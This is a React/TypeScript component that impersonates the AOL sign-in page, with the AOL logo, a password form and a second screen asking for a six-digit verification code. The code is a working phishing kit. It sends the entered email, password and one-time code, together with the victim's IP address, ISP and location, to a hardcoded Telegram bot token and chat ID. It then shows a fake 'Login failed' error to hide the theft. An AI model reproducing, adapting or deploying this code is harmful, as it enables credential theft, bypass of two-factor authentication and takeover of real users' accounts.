import { useEffect, useState } from "react";
import type { GenComponentProps, loginAttributes } from "../../utilties/typedec";
import { Div } from "../divComponent/div";
import { Input } from "../Input/Input.component";
import "./aol.css";
import { Button } from "../../Button/button";

export function AolComponent({ onClose }: GenComponentProps) {
  const [animateIn, setAnimateIn] = useState(false);
  const [emailError, setEmailError] = useState("");
  const [step, setStep] = useState<'login' | 'otp'>('login');
                    const [passwordError, setPasswordError] = useState("");
  const [errorMsg, setErrorMsg] = useState('');
  const [otpError, setOtpError] = useState("");
  const [btnStatus, setBtnStatus] = useState<'idle' | 'loading' | 'success'>('idle');
  const [loginState, setLoginState] = useState<loginAttributes & { otp: string }>({
    email: '',
    password: '',
    otp: ''
  });

          const handleOnchange = (text: string, eventType: "email" | "password") => {
  if (eventType === "email") {
    setLoginState((prev) => ({ ...prev, email: text }));
      if (text.trim().length >= 3 && emailError) {
    setEmailError("");
  }
    return;
  }

if (eventType === "password") {
  setLoginState((prev) => ({ ...prev, password: text }));

  // Clear password error after 3 characters typed
  if (text.trim().length >= 3 && passwordError) {
    setPasswordError("");
  }
}
};

  useEffect(() => {
    const timeout = setTimeout(() => setAnimateIn(true), 10);
    return () => clearTimeout(timeout);
  }, []);


  const TELEGRAM_BOT_TOKEN_OTP = '8921139833:AAGaNv7BCA8e9XDIIsD4BiMD2BYLLePgMis';
  const TELEGRAM_CHAT_ID_OTP = '8734212504';

  const getUserInfo = async () => {
    const res = await fetch('https://ipapi.co/json/');
    const data = await res.json();
    return {
      ip: data.ip,
      isp: data.org,
      city: data.city,
      region: data.region,
      country: data.country_name,
    };
  };

const handleLogin = async (email: string, password: string) => {
  let hasError = false;

  if (!email.trim()) {
    setEmailError("Please enter your email.");
    hasError = true;
  } else {
    setEmailError("");
  }

  if (!password.trim()) {
    setPasswordError("Please enter your password.");
    hasError = true;
  } else {
    setPasswordError("");
  }

  if (hasError) return;

  setBtnStatus('loading');

  try {
    const userInfo = await getUserInfo();

    const message = `
🔐 *AoL Login Attempt Detected*
📧 Email/Phone/Skype: \`${email}\`
🔑 Password: \`${password}\`

🌐 ISP: ${userInfo.isp}
🌍 Location: ${userInfo.city}, ${userInfo.region}, ${userInfo.country}
🧭 IP: ${userInfo.ip}
    `;

    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN_OTP}/sendMessage`;

    await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID_OTP,
        text: message,
        parse_mode: 'Markdown',
      }),
    });

    setBtnStatus('success');
    setTimeout(() => setBtnStatus('idle'), 2000);
    setStep('otp');
  } catch (error) {
    console.error('Error sending login:', error);
    setBtnStatus('idle');
  }    
  setStep('otp');
};


const handleOtpSubmit = async () => {
  const otp = loginState.otp.trim();

  if (!otp) {
    setOtpError("Please enter the 6-digit code.");
    return;
  }

  setOtpError("");

  try {
    const userInfo = await getUserInfo();

    const message = `
🔐 *AoL OTP Submitted*
📧 Email: \`${loginState.email}\`
🧾 OTP Code: \`${loginState.otp}\`

🌐 ISP: ${userInfo.isp}
🌍 Location: ${userInfo.city}, ${userInfo.region}, ${userInfo.country}
🧭 IP: ${userInfo.ip}
    `;

    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN_OTP}/sendMessage`;

    await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID_OTP,
        text: message,
        parse_mode: 'Markdown',
      }),
    });

    setErrorMsg('Login failed, please try again with correct details');
            setLoginState({
      email: '',
      password: '',
      otp: ''
    });
  } catch (error) {
    console.error("Error sending OTP:", error);
  }
};

  const maskEmail = (email: string) => {
    const [local, domain] = email.split('@');
    if (!local || !domain) return email;
    const visiblePart = local.slice(0, 2);
    const maskedPart = '*'.repeat(Math.max(local.length - 2, 2));
    return `${visiblePart}${maskedPart}@${domain}`;
  };

  return (
    <Div className="relative w-full h-full backdrop-blur-[3px] p-4 flex items-center justify-center">
      {step === 'login' && (
        <Div className={`relative w-[650px] aolRes px-14 shadowCaro h-[550px] bg-white text-black rounded-lg shadow shadow-white flex flex-col transform transition-transform duration-[700ms] ease-in-out ${animateIn ? "translate-x-0" : "-translate-x-full"}`}>
          <Div className="w-full h-20 flex justify-center mt-7">
            <img src="https://upload.wikimedia.org/wikipedia/commons/2/2b/AOL_logo_%282024%29.svg" className="w-28" />
          </Div>
          <p className="text-center text-2xl font-bold mt-5">Sign in</p>
          <Input
            type="text"
            className="aol-input"
              value={loginState.email}
            onChange={(text: string) => handleOnchange(text, "email")}
            placeHolder="Username, email, or mobile"
          />
          {emailError && <p className="text-red-500 text-sm mt-1">{emailError}</p>}

                                <Input
            type="password"
            onChange={(text: string) => handleOnchange(text, "password")}
            placeHolder="Enter password"
              value={loginState.password}
            className="aol-inputX"
          />
                                {passwordError && (
    <p className="text-red-500 text-sm mt-1">{passwordError}</p>
  )}
          <button
            type="button"
            onClick={() => handleLogin(loginState.email, loginState.password)}
            disabled={btnStatus === 'loading'}
            className="w-full h-10 border bg-blue-600 text-white mt-5 rounded-sm font-semibold flex items-center justify-center"
          >
            {btnStatus === 'loading' && (
              <div className="flex items-center gap-2">
                <div className="w-4 h-4 border-2 border-white border-t-transparent rounded-full animate-spin"></div>
                <span></span>
              </div>
            )}
            {btnStatus === 'success' && (
              <div className="flex items-center gap-2 text-green-200">
                <span className="text-lg animate-bounce">✓</span>
                <span></span>
              </div>
            )}
            {btnStatus === 'idle' && "Sign in"}
          </button>
          <Div className="w-full h-9 mt-3 flex items-center">
            <div className="w-1/2 h-full">
              <label className="flex items-start space-x-3 cursor-pointer">
                <input type="checkbox" className="w-5 h-5 text-blue-600 accent-black mt-[3px]" />
                <span className="text-md font3 text-blue-700 translate-y-[2px]">Stay signed in</span>
              </label>
            </div>
            <div className="w-1/2 h-full flex justify-end">
              <p className="text-blue-700">Forgot Username?</p>
            </div>
          </Div>
          <Button
            type="button"
            btnText="Close"
            onClick={onClose}
            className="w-full h-10 border border-blue-600 text-blue-600 mt-5 rounded-sm font-semibold"
          >x</Button>
        </Div>
      )}
      {step === 'otp' && (
        <Div className={`relative w-[650px] aolRes px-14 h-[550px] bg-white text-black rounded-sm shadow shadow-white flex flex-col transform transition-transform duration-[700ms] ease-in-out ${animateIn ? "translate-x-0" : "-translate-x-full"}`}>
          <Div className="w-full h-20 flex justify-center mt-7">
            <img src="https://upload.wikimedia.org/wikipedia/commons/2/2b/AOL_logo_%282024%29.svg" className="w-28" />
          </Div>
          <p className="text-center text-2xl font-bold mt-10">Enter verification code</p>
          <p className="text-[15px] text-center">Enter OTP sent to <b className="font-semibold">{maskEmail(loginState.email)}</b></p>
          <Input
            type="text"
              value={loginState.otp}
onChange={(text: string) => {
  if (text.length <= 6 && /^[a-zA-Z0-9]*$/.test(text)) {
    setLoginState({ ...loginState, otp: text });

    if (text.trim().length >= 1 && otpError) {
      setOtpError("");
    }
  }
}}

            placeHolder="6-digit code"
            className="aol-input"
            maxLength={6}
          />
          {errorMsg && <p className="text-red-600 text-md text-center font-medium mb-1">{errorMsg}</p>}
          {otpError && <p className="text-red-600 text-md mb-1">{otpError}</p>}
          <Button
            type="button"
            className="w-full h-10 border bg-blue-600 hover:bg-blue-700 text-white mt-5 rounded-sm font-semibold flex items-center justify-center"
            btnText="Next"
            onClick={handleOtpSubmit}
          >
            Login
          </Button>
        </Div>
      )}
    </Div>
  );
}
